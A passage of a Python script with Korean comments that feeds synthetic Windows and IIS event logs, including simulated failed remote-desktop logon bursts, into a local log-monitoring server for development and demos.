                # 서버 재시작 중일 수 있다 (개발 모드 자동 재시작) → 잠시 후 다시 (실제 에이전트도 재시도한다)
                if attempt == retries:
                    sys.exit(f"서버에 연결할 수 없습니다 ({self.url}): {error}")
                time.sleep(min(2 ** attempt, 10))


def daytime_weight(at: datetime) -> float:
    hour = at.astimezone(KST).hour
    return 1.0 if 8 <= hour < 19 else 0.35


def attack_burst(at: datetime) -> list[dict]:
    """외부 IP 한 곳에서 원격 데스크톱(LogonType 10)으로 무차별 대입하는 장면."""
    ip = random.choice(ATTACKER_IPS)
    return [win_record("DC-01", at + timedelta(seconds=i * 2), TEMPLATE["logon_fail"], ip, "10", random.choice(USERS))
            for i in range(40)]


def backfill(sender: Sender, hours: float, per_hour: int) -> None:
    now = datetime.now(timezone.utc)
    start = now - timedelta(hours=hours)
    # IIS 는 파일마다 머리줄이 먼저 나온다
    records = [r for h in IIS_HOSTS for r in (iis_header(h, start), httperr_record(h, start, HTTPERR_HEADER))]
    for host, kind, weight in HOSTS:
        n = int(hours * per_hour * weight)
        for _ in range(n):
            at = start + timedelta(seconds=random.uniform(0, hours * 3600))
            if random.random() > daytime_weight(at):
                continue
            records += make_records(host, kind, at)
    records += attack_burst(now - timedelta(hours=min(hours, 5.5)))
    records.sort(key=lambda r: (r.get("date") or "", 0 if r.get("log", "").startswith("#") else 1))
    print(f"과거 {hours}시간 데이터 {len(records):,}건 전송 중…")
    sender.send(records)
    sender.send([heartbeat(h) for h, _, _ in HOSTS if h != OFFLINE_HOST])


def run_live(sender: Sender, rate: float, duration: float = 0) -> None:
    """duration > 0 이면 그 초만큼만 보내고 끝낸다 — 백그라운드로 띄워 두고 잊어도 DB 를 계속 채우지 않게."""
    print(f"실시간 전송 시작 (초당 약 {rate}건). " + (f"{duration:g}초 뒤 종료" if duration > 0 else "Ctrl+C 로 종료"))
    started = time.time()
    last_hb = 0.0
    weights = [w for _, _, w in HOSTS]
    started_at = datetime.now(timezone.utc)
    sender.send([r for h in IIS_HOSTS for r in (iis_header(h, started_at), httperr_record(h, started_at, HTTPERR_HEADER))])
    while duration <= 0 or time.time() - started < duration:
        now = datetime.now(timezone.utc)
        batch = []
        for _ in range(max(0, int(random.gauss(rate, rate / 3)))):
            host, kind, _ = random.choices(HOSTS, weights)[0]
            if host == OFFLINE_HOST:
                continue
            batch += make_records(host, kind, now - timedelta(milliseconds=random.randint(0, 900)))
        # 가끔 오류 이벤트를 몰아서 (화면에서 눈에 띄게)
        if random.random() < 0.02:
            host = random.choice(["WEB-01", "APP-01"])
            batch += [win_record(host, now, TEMPLATE["app_error"]) for _ in range(random.randint(3, 8))]
        if random.random() < 0.003:
            batch += attack_burst(now)
        if time.time() - last_hb >= 30:
            alive = [h for h, _, _ in HOSTS if h != OFFLINE_HOST and not (h == STALE_HOST and time.time() - started > 60)]
            batch += [heartbeat(h) for h in alive]
            last_hb = time.time()
        if batch:
            sender.send(batch)
        time.sleep(1)


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    parser.add_argument("--url", default="http://localhost:6976", help="수집 주소 (서버의 WLM_INGEST_PORT, 기본 6976)")
    parser.add_argument("--key", default="dev-ingest-key", help="WLM_INGEST_API_KEYS 중 하나")
    parser.add_argument("--backfill-hours", type=float, default=24)
    parser.add_argument("--per-hour", type=int, default=120, help="과거 데이터: PC 한 대당 시간당 이벤트 수")
    parser.add_argument("--rate", type=float, default=4, help="실시간: 초당 이벤트 수")
    parser.add_argument("--once", action="store_true", help="과거 데이터만 넣고 종료")
    parser.add_argument("--duration", type=float, default=0, help="실시간 전송을 이 초만큼만 (0 = Ctrl+C 까지)")
    parser.add_argument("--event-data", action="store_true",
                        help="Windows 이벤트에 EventData 맵도 (이름을 보내는 에이전트 흉내 — 지금 에이전트는 보내지 않음)")
    args = parser.parse_args()
    global EVENT_DATA
    EVENT_DATA = args.event_data

    sender = Sender(args.url, args.key)
    if args.backfill_hours > 0:
        backfill(sender, args.backfill_hours, args.per_hour)
    if not args.once:
        try:
            run_live(sender, args.rate, args.duration)
        except KeyboardInterrupt:
            print("\n종료")


if __name__ == "__main__":
    main()
